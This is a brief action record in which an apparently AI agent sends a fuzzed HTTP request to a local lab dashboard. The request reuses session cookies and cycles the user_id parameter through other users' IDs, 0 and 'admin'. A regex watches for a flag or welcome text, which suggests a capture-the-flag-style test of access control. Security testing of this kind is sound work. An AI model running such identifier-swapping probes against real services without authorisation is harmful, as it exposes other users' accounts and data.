# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"fuzztag":true,"headers":{"Cookie":"auth_token=eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VybmFtZSI6InRlc3QiLCJ1c2VyX2lkIjoxMDAzMiwidXNlcl90eXBlIjoiY3VzdG9tZXIifQ.ubKxvL3U9FouYhgqbsNNfV7C6iaVCJ83foZ1bq8roEs; session=eyJ1c2VyX2lkIjoxMDAzMn0.aw2hwQ.cKOF0xydXu9I3LmtyvXUWtCjtPo"},"identifier":"dashboard_uid_query","max-body-size":800,"max-requests":6,"method":"GET","query":{"user_id":"{{list(10019|10032|0|admin)}}"},"regexp-match":"Welcome|flag\\{|user_id","timeout":10,"url":"http://127.0.0.1:32825/dashboard"}}
```

